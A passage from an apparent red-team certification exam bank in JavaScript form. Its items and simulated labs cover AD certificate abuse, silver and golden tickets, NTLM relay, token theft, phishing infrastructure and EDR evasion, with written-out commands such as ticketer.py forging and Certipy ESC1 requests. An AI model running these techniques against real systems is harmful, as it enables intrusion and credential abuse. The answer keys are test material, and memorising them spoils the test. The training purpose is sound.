      type: "scenario",
      domain: "Red Team OPSEC",
      points: 20,
      prompt: "HANDS-ON — Post-mortem the burn from the endpoint telemetry.",
      scenario: {
        brief:
          "Wave 2's implant was quarantined within minutes of delivery. You have the Sysmon capture from the victim host and the estate's standard egress policy. Identify the combined OPSEC failures.",
        artifacts: [
          {
            name: "Sysmon EID 1 (process create)",
            body:
              "UtcTime: 2024-03-11 09:14:22.103\n" +
              "Image: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\n" +
              "ParentImage: C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE\n" +
              "CommandLine: powershell.exe -w hidden -nop -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AA==\n" +
              "User: CORP\\j.novak",
          },
          {
            name: "Sysmon EID 3 (network)",
            body:
              "Image: powershell.exe\n" +
              "Destination: 198.51.100.77:443 (raw IP, no DNS resolution logged)\n" +
              "User: CORP\\j.novak",
          },
          {
            name: "estate policy note",
            body:
              "All user-tier egress is forced via explicit proxy 10.20.0.7:8080 (WPAD-enforced, direct 443 blocked and alerted).\n" +
              "Office apps may not spawn script interpreters — EDR rule 'OfficeSpawnsScript' enabled since wave 1.",
          },
        ],
        task: "Which combined mistakes most plausibly burned the implant?",
        format: "Pick one option.",
      },
      options: [
        "The Office-parent spawning an encoded PowerShell, plus direct-to-IP egress that violates the estate's forced-proxy policy — multiple high-fidelity signals at once",
        "The base64 blob was too short to be a real payload, flagging a sandbox check",
        "64-bit PowerShell is always flagged on this estate",
        "Nothing specific — Sysmon visibility alone means every implant burns instantly",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Three independent detections stacked: the Office→script-interpreter parent-child pattern (an enabled EDR rule), the base64 -enc command line (signature-grade), and raw-IP egress bypassing the WPAD-forced proxy (network policy violation, also a DNS-less anomaly). Each alone is alert-worthy; together they guarantee a fast quarantine. The fixes: trusted-loader execution path, no encoded command lines, and routing through allowed egress.",
      },
    },
    // ---- Q63 coercion relay chain ----
    {
      idx: 63,
      type: "mcq",
      domain: "Active Directory Attacks",
      points: 10,
      prompt:
        "You coerce DC01's machine account to authenticate to your listener (PetitPotam, MS-EFSRPC). What relay target and follow-up yields domain takeover, and which control breaks the chain?",
      options: [
        "Relay the DC's NTLM into the AD CS web enrollment endpoints (ESC8-class), enroll for a DC-authentication certificate, then authenticate as the DC (e.g., LDAPS) and DCSync — broken by enforcing LDAP channel binding/EPA and SMB signing so relays fail",
        "Relay to the krbtgt service and mint a golden ticket from the response",
        "Relay to the WSUS server and push a malicious update — broken by HTTPS-only WSUS",
        "Relay to an IIS app pool and steal appsettings — broken by disabling IIS entirely",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "ESC8 is the NTLM-relay-to-AD-CS-enrollment pattern: the coerced DC's authentication becomes a certificate enrollment, and a DC-auth cert authenticates as the domain controller for DCSync-grade attacks. The standing defenses are channel binding/Extended Protection for Authentication on LDAP(S) plus enforced SMB signing — authentication that cannot be replayed into a signed channel. Longer passwords do nothing: the relay never cracks a credential.",
      },
    },
    // ---- Q64 spawnto ----
    {
      idx: 64,
      type: "mcq",
      domain: "C2 Infrastructure",
      points: 10,
      prompt:
        "Your post-exploitation block sets `spawnto x64 runonce.exe` instead of the framework default. Why does that matter for OPSEC?",
      options: [
        "Fork-and-run jobs (screenshot, keylogger, in-memory tool execution) spawn as children of that process — a plausible native binary keeps the process tree boring, while the default rundll32.exe-children-everywhere pattern is a well-known tell",
        "It changes the beacon's sleep and jitter defaults for spawned jobs",
        "It disables ETW providers inside every child process",
        "It makes the payload compile to 64-bit instead of 32-bit",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "spawnto defines the sacrificial process your post-ex jobs live in. Analysts pivot on process trees: WINWORD spawning rundll32.exe with no document context is a hunt rule; a benign, contextually-plausible binary blends far better. It has no effect on sleep, ETW, or architecture — it is purely about what the tree looks like in the EDR's process view.",
      },
    },
    // ---- Q65 practical: silver ticket ----
    {
      idx: 65,
      type: "practical",
      domain: "Kerberos Abuse",
      points: 30,
      prompt: "Practical lab — assemble the silver-ticket prerequisites and forge a TGS for the MSSQL service.",
      practical: {
        brief:
          "You hold the NT hash of svc_sqlsvc, the service account running MSSQL on sql01.corp.nordwind.test, and an ops box with impacket. Forge a silver ticket to hit the database as administrator and extract the engagement marker. You need the exact SPN, the domain SID (without RID), and the service account's key — all staged in your loot.",
        task:
          "Collect the three silver-ticket prerequisites from the loot directory, forge the TGS with ticketer.py, authenticate to the SQL host with mssqlclient.py, and capture the engagement marker.",
        format: "rtd{snake_case_words}",
        env: {
          host: "ops-krb",
          user: "op",
          os: "Kali 2024.1 (impacket staged)",
          motd: "EV-114 silver ticket console — corp.nordwind.test (simulated)",
          files: {
            "/home/op/notes/plan.md":
              "Silver ticket prerequisites (assemble from /home/op/loot):\n" +
              "  1. exact SPN of the target service\n" +
              "  2. domain SID WITHOUT the RID\n" +
              "  3. service account key (rc4/NT here)\n" +
              "Forge: ticketer.py -nthash <hash> -domain-sid <sid> \\\n" +
              "          -domain corp.nordwind.test -spn <spn>\n" +
              "Then:   mssqlclient.py -k sql01.corp.nordwind.test\n" +
              "        (after KRB5CCNAME points at the forged ccache)",
            "/home/op/loot/lsass-excerpt.txt":
              "  Username : svc_sqlsvc\n" +
              "  Domain   : CORP\n" +
              "  * NTLM       : 9d4e8a7f6b5c4d3e2f1a0b9c8d7e6f5a\n" +
              "  (rc4_hmac key material — silver-ticket usable)",
            "/home/op/loot/lookupsid.txt":
              "rpcclient $ lookupsid corp.nordwind.test/k.weise 10.20.0.10\n" +
              "S-1-5-21-3770648738-2204324821-3291152859-500  administrator (RID 500)\n" +
              "S-1-5-21-3770648738-2204324821-3291152859-1105 k.weise\n" +
              "S-1-5-21-3770648738-2204324821-3291152859-1610 svc_sqlsvc",
            "/home/op/loot/spn-scan.txt":
              "[*] SPN: MSSQLSvc/sql01.corp.nordwind.test:1433 — svc_sqlsvc\n" +
              "[*] SPN: MSSQLSvc/sql01.corp.nordwind.test — svc_sqlsvc (legacy alias)",
            "/home/op/notes/commands.md":
              "ticketer.py -nthash <hash> -domain-sid <domain SID only> \\\n" +
              "  -domain corp.nordwind.test -spn MSSQLSvc/sql01.corp.nordwind.test:1433\n" +
              "mssqlclient.py -k sql01.corp.nordwind.test",
          },
          commands: {
            "ticketer.py":
              "Impacket ticketer — forging TGS\n" +
              "spn:        MSSQLSvc/sql01.corp.nordwind.test:1433\n" +
              "domain:     corp.nordwind.test\n" +
              "domain-sid: S-1-5-21-3770648738-2204324821-3291152859\n" +
              "nthash:     9d4e8a7f6b5c4d3e2f1a0b9c8d7e6f5a\n" +
              "user:       administrator\n" +
              "[+] silver TGS forged (rc4) — saved to /home/op/ticket.ccache\n" +
              "    export KRB5CCNAME=/home/op/ticket.ccache",
            "mssqlclient.py":
              "Impacket mssqlclient — KERBEROS auth (silver TGS accepted)\n" +
              "SQL> SELECT marker FROM ops.engagement_tokens;\n" +
              "marker\n" +
              "------------------------------\n" +
              "rtd{silver_ticket_mssqlsvc}",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{silver_ticket_mssqlsvc}"],
        explain:
          "The prerequisites come from the loot: the SPN `MSSQLSvc/sql01.corp.nordwind.test:1433`, the domain SID `S-1-5-21-3770648738-2204324821-3291152859` (RID stripped from the lookupsid output), and the svc_sqlsvc NT hash. ticketer.py forges the TGS (silver: encrypted with the service key, valid only for that SPN, no KDC contact), and mssqlclient.py -k uses it to query the marker table: rtd{silver_ticket_mssqlsvc}. Note the SID is passed WITHOUT the RID — a classic exam trap and a classic operational error.",
      },
    },
    // ---- Q66 refresh token inheritance ----
    {
      idx: 66,
      type: "mcq",
      domain: "Cloud & Entra ID",
      points: 10,
      prompt:
        "You steal a user's OAuth refresh token for a mail app in a tenant whose Conditional Access requires MFA. What happens when you redeem it from your infrastructure?",
      options: [
        "The refresh grant carries the original session's claims (including the MFA claim) — new access tokens keep flowing with no new interactive authentication, until the token is revoked or Continuous Access Evaluation kills the session",
        "MFA is re-challenged immediately because the token comes from a new IP",
        "Refresh tokens are strictly single-use, so the first redemption exhausts it and you gain nothing",
        "Conditional Access policies are only evaluated during interactive logon and never on token redemption",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Refresh-token theft is session theft: the grant already satisfies authentication and its claims flow into every derived token. CAE narrows the window for revocable events (user disabled, high-risk) but does not re-prompt MFA on redemption. This is why stolen token responses (network sniffing of the token endpoint, AiTM kits) are worse than stolen passwords, and why revocation is the remediation.",
      },
    },
    // ---- Q67 tradecraft opsec (multi) ----
    {
      idx: 67,
      type: "multi",
      domain: "Red Team OPSEC",
      points: 10,
      prompt:
        "Which of the following are OPSEC-correct tradecraft during post-exploitation on a monitored estate? (choose 3)",
      options: [
        "Run post-exploitation tooling in memory and avoid writing attacker binaries to disk",
        "Align beacon sleep and jitter to the compromised user's real working pattern",
        "Enumerate once, cache the results, and query the cache thereafter",
        "Reuse the same beacon profile and infrastructure across every client engagement",
        "Repeatedly run whoami /all and net group queries to verify your context between steps",
      ],
      answer: {
        type: "multi",
        idxs: [0, 1, 2],
        explain:
          "In-memory execution removes disk artifacts; pattern-matched callbacks look like the user's own traffic rhythm; and cached enumeration avoids re-generating the distinctive LDAP/NetBIOS query bursts that map to tooling. Cross-client infrastructure reuse is an attribution disaster (one burn follows you to the next client), and looping enumeration commands is exactly the high-frequency, high-fidelity signal OPSEC exists to suppress.",
      },
    },
    // ---- Q68 rdp restricted admin ----
    {
      idx: 68,
      type: "mcq",
      domain: "Lateral Movement",
      points: 10,
      prompt:
        "You hold a local-admin NT hash for APP02 and need an interactive RDP session there — no plaintext available. What makes that possible?",
      options: [
        "Restricted admin mode (mstsc /restrictedadmin, or FreeRDP /restricted-admin): the logon becomes a network logon, and the hash is used server-side — pass-the-hash over RDP",
        "Nothing — RDP strictly requires the plaintext password or a smartcard",
        "The /admin switch of mstsc, which skips credential validation",
        "RDP certificate pinning, which makes the credential type irrelevant",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Restricted admin mode changes the RDP logon from interactive (which would send the typed secret) to a network logon proven with the hash — the PtH analogue for RDP. It must be permitted on the target (restricted RDP logons not disabled); otherwise the connection is refused. The /admin switch only suppresses session settings, and certificate pinning is a server-authentication concern.",
      },
    },
    // ---- Q69 scenario: roe conflict ----
    {
      idx: 69,
      type: "scenario",
      domain: "Engagement Execution",
      points: 20,
      prompt: "HANDS-ON — Apply the ROE to a mid-engagement conflict.",
      scenario: {
        brief:
          "Day 9 of EV-114. You are about to run a loud credential-harvest step when two client realities collide: a production freeze nobody told you about, and an emergency change request. Read the ROE excerpt and the situation, then decide.",
        artifacts: [
          {
            name: "ROE excerpt (SOW appendix A)",
            body:
              "Scope: 10.20.0.0/16 — corp-owned assets only.\n" +
              "Change windows: any action that can disrupt production availability\n" +
              "  (service creation, memory-harvesting on business-critical hosts,\n" +
              "  restarts) is limited to 22:00–04:00 CET, or an approved emergency\n" +
              "  change ticket.\n" +
              "Client POC: reachable 24/7 via the deconfliction bridge.\n" +
              "Unscheduled production freezes: announced by the client POC on the\n" +
              "  bridge; all activity on affected systems pauses immediately.",
          },
          {
            name: "situation (bridge log, 15:41)",
            body:
              "SOC duty officer: 'Finance close starts NOW — ERP hosts are frozen\n" +
              "until further notice. No red activity on APP02/FILESRV01 until we\n" +
              "confirm.'\n" +
              "Your queued step: LSASS memory harvest on APP02 (business-critical,\n" +
              "listed in the freeze), scheduled for 15:45.",
          },
        ],
        task: "What is the correct action?",
        format: "Pick one option.",
      },
      options: [
        "Pause the harvest on APP02 immediately per the freeze notice, continue only on hosts outside the freeze, log the hold, and confirm resumption time on the bridge",
        "Run it anyway at 15:45 — the ROE already permits memory harvesting, and the freeze is not in writing",
        "Run it but 'carefully', since LSASS harvesting rarely crashes anything",
        "Escalate to the client's CFO to overrule the SOC duty officer",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The freeze notice is a scope change delivered through the agreed channel — the correct response is immediate pause on affected systems, documentation, and confirmation of the resumption path. Harvesting memory on a frozen business-critical host risks exactly the availability impact the change-window rule exists to prevent, and 'it rarely crashes' is not a risk decision the operator owns. Escalating over the SOC's head is politics, not process.",
      },
    },
    // ---- Q70 diamond ticket ----
    {
      idx: 70,
      type: "mcq",
      domain: "Persistence & Trust Abuse",
      points: 10,
      prompt:
        "A 'diamond ticket' takes a legitimately issued TGT, decrypts it with the krbtgt key, edits the PAC (groups, lifetimes), and re-encrypts it. What is the operational advantage over a classic golden ticket?",
      options: [
        "A genuine 4768 TGT-issuance event exists on the DC — the forged-PAC ticket does not trip 'logon without TGT issuance' detections, because the KDC really did issue it",
        "It requires no krbtgt key material at all",
        "It survives a double krbtgt password reset",
        "It is honored in forests where golden tickets are blocked by a policy flag",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Diamond tickets keep the legitimate issuance trail: the DC issued the TGT, so the 4624-without-4768 anomaly disappears — only the PAC contents are forged. You still need the krbtgt key (it's how you decrypt and re-encrypt), and a krbtgt roll kills it like any golden ticket. It is a detection-economics upgrade, not a different primitive.",
      },
    },
    // ---- Q71 burned infrastructure response ----
    {
      idx: 71,
      type: "mcq",
      domain: "Red Team OPSEC",
      points: 10,
      prompt:
        "Mid-engagement, your C2 front domain is publicly sinkholed and flagged, but a third of your beacons still call it. What is the correct first move?",
      options: [
        "Stop or pause callback tasking on affected beacons (per ROE kill criteria), rotate the front/route, and notify the client through the deconfliction channel — don't let burned infrastructure keep generating IOCs tied to your operation",
        "Do nothing — sinkholes are passive and the beacons will re-connect eventually",
        "Increase beacon sleep so the sinkhole sees less traffic and loses interest",
        "Move only the team server IP; the beacons will follow automatically",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Burned infrastructure keeps producing evidence against you with every callback: connection logs to a known-bad domain are exactly what the SOC will hunt. The discipline is hold → rotate (new domain/route, not just a new IP — DNS follows the domain) → notify per the ROE. Letting beacons hammer a sinkhole is free attribution for the defense.",
      },
    },
    // ---- Q72 motw-bypassing packaging ----
    {
      idx: 72,
      type: "mcq",
      domain: "Phishing Infrastructure",
      points: 10,
      prompt:
        "Which delivery packaging prevents the Mark-of-the-Web (Zone.Identifier ADS) from propagating to the inner payload when the user opens it on a default Windows 10 build?",
      options: [
        "An ISO/IMG/VHD container — mounting a volume does not copy the Zone.Identifier stream onto the files inside, so the LNK/loader executes without the unblock prompt",
        "A standard ZIP archive — extraction tools drop the ADS on decompression but Windows ignores it",
        "A password-protected ZIP, since the password layer strips alternate data streams",
        "An .eml attachment forwarded through the gateway, because mail attachments never receive MotW",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "MotW propagates through file-copy and extraction paths that copy ADS — but mounting a container volume presents the files through the filesystem without copying them, so no Zone.Identifier lands on the inner payload. That mechanism is why ISO/IMG delivery became the standard phishing pattern (with defenders responding by flagging mounted-container execution). ZIPs propagate MotW to extracted files, passwords don't strip ADS, and mail attachments absolutely receive MotW on save.",
      },
    },
    // ---- Q73 domain fronting today ----
    {
      idx: 73,
      type: "mcq",
      domain: "C2 Infrastructure",
      points: 10,
      prompt:
        "Classic domain fronting (TLS SNI = allowed.example, HTTP Host = your-c2) largely stopped working against major CDNs after 2018–2020. Why, and what replaced it operationally?",
      options: [
        "Major CDNs began enforcing Host-header/SNI consistency — operators moved to allow-listed CNAME chains and legitimately-provisioned domains where SNI and Host match a hostname the client already permits",
        "TLS 1.3 encrypts the SNI field by default, breaking the mismatch trick",
        "Browsers refused to send mismatched Host headers, and C2 had to follow",
        "Fronting was outlawed by the CDNs' acceptable-use policies, which are technically enforced at the TLS layer",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Fronting died of enforcement: CDNs return errors or the wrong vhost when Host and SNI disagree, so the mismatch no longer routes. The successor pattern is CNAME-chained, properly-certificated fronts on infrastructure the client's proxies already allow — SNI and Host genuinely match, so there is nothing to mismatch-detect. ECH is not deployed broadly enough to explain the change, and AUP text was never the technical control.",
      },
    },
    // ---- Q74 adminsdholder persistence ----
    {
      idx: 74,
      type: "mcq",
      domain: "Persistence & Trust Abuse",
      points: 10,
      prompt:
        "You modify the DACL on cn=AdminSDHolder,cn=System,dc=corp,dc=nordwind,dc=test to grant your user Full Control over the protected groups. Why does that constitute stealthy persistence?",
      options: [
        "SDProp runs hourly (default) and stamps the AdminSDHolder's DACL template onto Domain Admins and every other protected account — your grant keeps silently re-applying without touching the accounts directly",
        "The AdminSDHolder object is replicated to every DC's local SAM database at boot",
        "Protected groups inherit their membership lists from AdminSDHolder, so you are added to Domain Admins automatically",
        "AdminSDHolder stores a cached copy of all protected accounts' hashes that you can DCSync",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "AdminSDHolder is the security-descriptor template: the Security Descriptor Propagator re-applies it to protected principals on a default 60-minute cycle, which turns a single one-time edit into a self-renewing ACL grant. It does not manage group membership or store hashes — the trick is purely that your permission keeps coming back, which also makes it awkward to remove if the blue team doesn't know to fix the template itself.",
      },
    },
    // ---- Q75 practical: phishing stack ----
    {
      idx: 75,
      type: "practical",
      domain: "Phishing Infrastructure",
      points: 30,
      prompt: "Practical lab — recover the GoPhish admin API key from the phishing stack and pull the campaign report.",
      practical: {
        brief:
          "You run the phishing stack for EV-114: GoPhish lives on an internal server (phish-01) with its admin API bound to localhost only. The campaign lead lost the admin API key, but it was stashed on the server. Recover it, query the campaigns endpoint, and capture the engagement marker.",
        task:
          "Connect to the phishing server, locate the GoPhish admin API key in the staged files, call the campaigns API on the local admin listener, and capture the engagement marker from the response.",
        format: "rtd{snake_case_words}",
        env: {
          host: "ops-bastion",
          user: "op",
          os: "Ubuntu 22.04 (phishing campaign console)",
          motd: "EV-114 phishing stack console",
          files: {
            "/home/op/infra/phish-stack.md":
              "Phishing stack (EV-114):\n" +
              "  GoPhish server: phish-01 (ssh op@phish-01)\n" +
              "  admin API: https://localhost:3333 on phish-01 (self-signed TLS)\n" +
              "  campaign lead lost the admin API key — it was exported to a\n" +
              "  notes file on phish-01 during the last enrollment.\n" +
              "API calls: curl -k https://localhost:3333/api/campaigns/ \\\n" +
              "            -H 'Authorization: <api key>'",
            "/home/op/.bash_history":
              "ssh op@phish-01\n" +
              "curl -k https://localhost:3333/api/campaigns/ -H 'Authorization: <key>'",
            "/home/op/infra/domains.csv":
              "sending-domain,purpose,status\n" +
              "nordwind-logistics.info,executive wave,warmed\n" +
              "staff-portal-nordwind.info,credential harvest,warmed\n" +
              "mail-relay.nordwind-cdn.test,relay,alive",
            "/home/op/notes/escalation.md":
              "Wave metrics so far: sent 412, opened 203, clicked 97, submitted 58.\n" +
              "Phase 3 (device-code reminders) still in draft — blocked on the\n" +
              "admin API key recovery.",
            "/home/op/infra/mail-relay.conf":
              "# outbound relay (postfix) — EV-114\n" +
              "relayhost = [mail-relay.nordwind-cdn.test]:587\n" +
              "smtp_tls_security_level = encrypt\n" +
              "sasl_password_maps = hash:/etc/postfix/sasl_passwd (root-only)",
          },
          systems: [
            {
              host: "phish-01",
              user: "op",
              os: "Ubuntu 22.04 (GoPhish 0.12)",
              motd: "phish-01 — GoPhish campaign server (simulated)",
              files: {
                "/opt/gophish/config.json":
                  '{\n' +
                  '  "admin_server": {\n' +
                  '    "listen_url": "127.0.0.1:3333",\n' +
                  '    "use_tls": true\n' +
                  '  },\n' +
                  '  "phish_server": {\n' +
                  '    "listen_url": "0.0.0.0:80",\n' +
                  '    "use_tls": false\n' +
                  '  },\n' +
                  '  "db_name": "sqlite3",\n' +
                  '  "db_path": "gophish.db",\n' +
                  '  "migrations_prefix": "db/db_"\n' +
                  '}',
                "/home/op/notes/api-key.txt":
                  "GoPhish admin API key (exported after last enrollment):\n" +
                  "2236d0f8b1a94e5c8d3f7a90e2c4b6a1",
                "/var/log/gophish/gophish.log":
                  "2024/03/11 09:02:11 [INFO] campaign launched: EV-114 Phase 2\n" +
                  "2024/03/11 09:02:12 [INFO] worker: background send started (412 recipients)\n" +
                  "2024/03/11 12:44:03 [INFO] campaign EV-114 Phase 2: emails sent (100%)\n" +
                  "2024/03/11 14:01:55 [INFO] admin api: GET /api/campaigns/ (from localhost)",
                "/opt/gophish/templates/ev114-landing.html":
                  "<!doctype html>\n" +
                  "<html><body>\n" +
                  "  <h1>Nordwind Staff Portal</h1>\n" +
                  "  <!-- credential form posts to the phish server -->\n" +
                  "  <form action='/post' method='POST'>...</form>\n" +
                  "</body></html>",
                "/home/op/notes/relay.md":
                  "Sending domains are SPF/DKIM-signed and DMARC-aligned\n" +
                  "(look-alike domains we legitimately control). Relay auth\n" +
                  "lives in /etc/postfix/sasl_passwd (root-only).",
              },
              commands: {
                "curl -k https://localhost:3333/api/campaigns/":
                  '{"campaigns":[' +
                  '{"id":14,"name":"EV-114 Phase 2 - Finance approvals","status":"Emails Sent",' +
                  '"stats":{"sent":412,"opened":203,"clicked":97,"submitted":58}},' +
                  '{"id":15,"name":"EV-114 Phase 3 - Device-code reminders","status":"Draft"}' +
                  '],"engagement_marker":"rtd{gophish_campaign_marker}"}',
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{gophish_campaign_marker}"],
        explain:
          "On phish-01, config.json confirms the admin API binds 127.0.0.1:3333 with TLS, and the operator's stash at /home/op/notes/api-key.txt holds the key `2236d0f8b1a94e5c8d3f7a90e2c4b6a1`. Calling `curl -k https://localhost:3333/api/campaigns/ -H 'Authorization: 2236d0f8b1a94e5c8d3f7a90e2c4b6a1'` (the invocation shape is in the stack notes and history) returns the campaign list plus the marker rtd{gophish_campaign_marker}. Binding the admin API to localhost only is correct GoPhish hardening — it just means the operator must pivot through the server itself.",
      },
    },
    // ---- Q76 relay target selection ----
    {
      idx: 76,
      type: "mcq",
      domain: "Lateral Movement",
      points: 10,
      prompt:
        "You are about to run ntlmrelayx with a coerced authentication in hand. Recon shows:\n\n```\nHost A 10.20.8.14 (APP01):  message signing enabled and required\nHost B 10.20.8.22 (WEB01):  message signing enabled but not required\nHost C 10.20.8.31 (DEV01):  message signing enabled and required\n```\n\nWhich host accepts a relayed SMB logon?",
      options: [
        "WEB01 — 'not required' means the relayed session proceeds without a mutually signed transcript",
        "APP01 — required signing only applies to domain logons, and relayed ones are local",
        "DEV01 — SMB3 signing is ignored once the relay uses NTLMv2",
        "None — signing enforcement is a domain-wide policy that applies identically everywhere",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "SMB signing 'required' kills relays (the relay can't produce a signed transcript it never negotiated); 'enabled but not required' leaves the downgrade path open, which is exactly what ntlmrelayx looks for. APP01 and DEV01 refuse the relayed session. This is why hardening guidance is 'enforce, don't just enable' signing across the estate, and why pre-engagement SMB2 security-mode scanning matters.",
      },
    },
    // ---- Q77 roe elements (multi) ----
    {
      idx: 77,
      type: "multi",
      domain: "Engagement Execution",
      points: 10,
      prompt:
        "Which of the following are standard Rules-of-Engagement elements for an adversary-emulation engagement? (choose 3)",
      options: [
        "A defined notification and deconfliction channel with the client SOC, staffed during engagement hours",
        "Evidence handling and retention requirements for everything you capture",
        "Explicit out-of-scope systems and the required behavior when they are encountered",
        "A guarantee that the red team will never trigger a single detection",
        "Pre-authorization to disable or uninstall endpoint security tooling wherever encountered",
      ],
      answer: {
        type: "multi",
        idxs: [0, 1, 2],
        explain:
          "ROEs codify the operational contract: how to talk to the client during the op, what you may keep and for how long, and where the boundaries sit. No serious engagement promises zero detections (that inverts the exercise) or pre-authorizes disabling defenses — tampering with security tooling is almost always a hard boundary requiring explicit, per-instance approval.",
      },
    },
    // ---- Q78 seamless sso computer account ----
    {
      idx: 78,
      type: "mcq",
      domain: "Cloud & Entra ID",
      points: 10,
      prompt:
        "corp.nordwind.test uses Entra ID Seamless SSO. You compromise the on-prem AZUREADSSOACC$ computer account's key material. What does that enable?",
      options: [
        "Forging Kerberos tickets that the Seamless SSO flow accepts — obtaining cloud sessions for synced users without their passwords or MFA, because the flow trusts that machine account's key",
        "Resetting every synced user's cloud password from the on-prem side",
        "Bypassing all Pass-through Authentication agents network-wide",
        "Reading the Entra ID audit log directly via a Kerberized LDAP bind",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Seamless SSO is Kerberos under the hood: browsers on domain-joined machines request a ticket for the AZUREADSSOACC$ account's SPN, and Entra validates it to sign the user in silently. With that account's key you can mint tickets for arbitrary synced users — the documented Seamless-SSO attack — so the account must be treated (and monitored) like a domain-tier-0 credential. It grants none of the directory-administration powers the distractors describe.",
      },
    },
    // ---- Q79 scenario: adcs esc1 ----
    {
      idx: 79,
      type: "scenario",
      domain: "Active Directory Attacks",
      points: 20,
      prompt: "HANDS-ON — Turn the certificate template audit into an impersonation plan.",
      scenario: {
        brief:
          "You are a standard Domain Users member with enrollment rights on a web-server template in corp.nordwind.test. Certipy's audit output is below; the CA is reachable. Decide the exact abuse.",
        artifacts: [
          {
            name: "certipy find (excerpt)",
            body:
              "Template Name            : CORP-WebServer\n" +
              "Enabled                   : True\n" +
              "CA Name                   : CORP-NORDWIND-CA\n" +
              "Enrollee Supplies Subject : True  (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT)\n" +
              "EKUs                      : Client Authentication, Server Authentication\n" +
              "Enrollment Rights         : CORP\\Domain Users, CORP\\Domain Computers\n" +
              "Manager Approval          : Disabled\n" +
              "Issuance Requirements     : None",
          },
          {
            name: "operator context",
            body:
              "Your principal: k.weise (Domain Users only, no admin anywhere)\n" +
              "Target: administrator@corp.nordwind.test\n" +
              "Certipy staged. PKINIT Kerberos authentication is available in this forest.",
          },
        ],
        task: "Which single step converts Domain Users membership into Domain Admin impersonation?",
        format: "Pick one option.",
      },
      options: [
        "Enroll in the template while supplying a subject Alt Name / UPN of administrator — the CA trusts the client-supplied subject and issues a client-authentication certificate for the DA (Certipy req -ca CORP-NORDWIND-CA -template CORP-WebServer -upn administrator@corp.nordwind.test)",
        "Export the CA's private key with the ESC1 primitive and forge certificates offline",
        "Relay your NTLM authentication to the CA's web enrollment endpoint and steal an issued cert",
        "Request the template with your own identity, then use the cert to reset the DA's password",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "This is ESC1: ENROLLEE_SUPPLIES_SUBJECT means the enrollee names the SAN, Domain Users can enroll, no manager approval, and a Client Authentication EKU — so the certificate you receive authenticates as whoever you claimed, including administrator. The CA's key never leaves the CA (that would be a different finding), ESC8 is a relay technique, and a cert issued for k.weise only authenticates as k.weise.",
      },
    },
    // ---- Q80 unmanaged powershell ----
    {
      idx: 80,
      type: "mcq",
      domain: "Evasion & AV Bypass",
      points: 10,
      prompt:
        "Why execute PowerShell through an unmanaged host (PowerPick-style custom .NET host) instead of powershell.exe?",
      options: [
        "It removes the powershell.exe process artifact and its process-level telemetry, while engine-level controls — AMSI, script-block logging, constrained language mode — still apply to the loaded engine unless separately bypassed",
        "It automatically disables AMSI for the loaded engine",
        "It encrypts all scripts at rest so disk forensics cannot recover them",
        "Sysmon is architecturally incapable of seeing .NET assemblies",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The win is the host process: no powershell.exe, no default profile/transcript behavior, no classic process telemetry pattern — you choose a boring parent. But the System.Management.Automation engine brings AMSI and script-block logging with it wherever it loads, and CLM follows AppLocker policy. Unmanaged PowerShell is a telemetry filter, not a bypass — the bypasses still have to be done deliberately.",
      },
    },
    // ---- Q81 ropc grant ----
    {
      idx: 81,
      type: "mcq",
      domain: "Cloud & Entra ID",
      points: 10,
      prompt:
        "Your spray list contains cloud-only Entra ID accounts. Which token grant fits password spraying against them, and why does it fail for the rest?",
      options: [
        "ROPC (resource-owner password-credential) — posts username/password directly for cloud-only principals with no interactive flow; it is rejected for accounts with MFA/CA enforcement and for federated (on-prem) authentication",
        "Authorization-code grant with PKCE, because the code-verifier bypasses MFA",
        "Device-code flow, because the victim enters the password for you",
        "Client-credentials flow, because it accepts user passwords as app secrets",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "ROPC is the programmatic password grant: password in, token out, no browser. It only works against cloud-only accounts without interactive-verification requirements — MFA/CA policies and federated domains reject it outright, and Microsoft blocks it for modern scenarios. That constraint profile is exactly what an operator enumerates before choosing a cloud spray strategy.",
      },
    },
    // ---- Q82 scenario: kirbi analysis ----
    {
      idx: 82,
      type: "scenario",
      domain: "Kerberos Abuse",
      points: 20,
      prompt: "HANDS-ON — Classify the captured ticket from its Rubeus dump.",
      scenario: {
        brief:
          "A teammate dumped a .kirbi from a compromised host's memory and asks you what they're holding before they use it. Read the ticket properties.",
        artifacts: [
          {
            name: "Rubeus /dump (excerpt)",
            body:
              "ServiceName              :  krbtgt/corp.nordwind.test\n" +
              "ServiceRealm             :  CORP.NORDWIND.TEST\n" +
              "ClientName               :  svc_helpdesk @ CORP.NORDWIND.TEST\n" +
              "KeyType                  :  rc4_hmac\n" +
              "TicketFlags              :  forwardable, renewable, proxied\n" +
              "StartTime                :  3/11/2024 9:00:00 PM\n" +
              "EndTime                  :  3/11/2034 9:00:00 PM",
          },
        ],
        task: "Name the forged artifact class this ticket represents (two words).",
        format: "Type the technique name (two words).",
      },
      answer: {
        type: "input",
        accepted: ["golden ticket", "golden-ticket"],
        explain:
          "The ServiceName is krbtgt/<domain> — the TGS-for-the-KDC pattern that only a TGT carries — combined with a ten-year lifetime and an rc4 key, which is the signature of a forged golden ticket (a legitimately issued TGT would show normal lifetimes, and a silver ticket would show a host service like cifs/ or HTTP/). Whoever holds the signing key for this can mint domain-wide access.",
      },
    },
    // ---- Q83 p2p beacons ----
    {
      idx: 83,
      type: "mcq",
      domain: "C2 Infrastructure",
      points: 10,
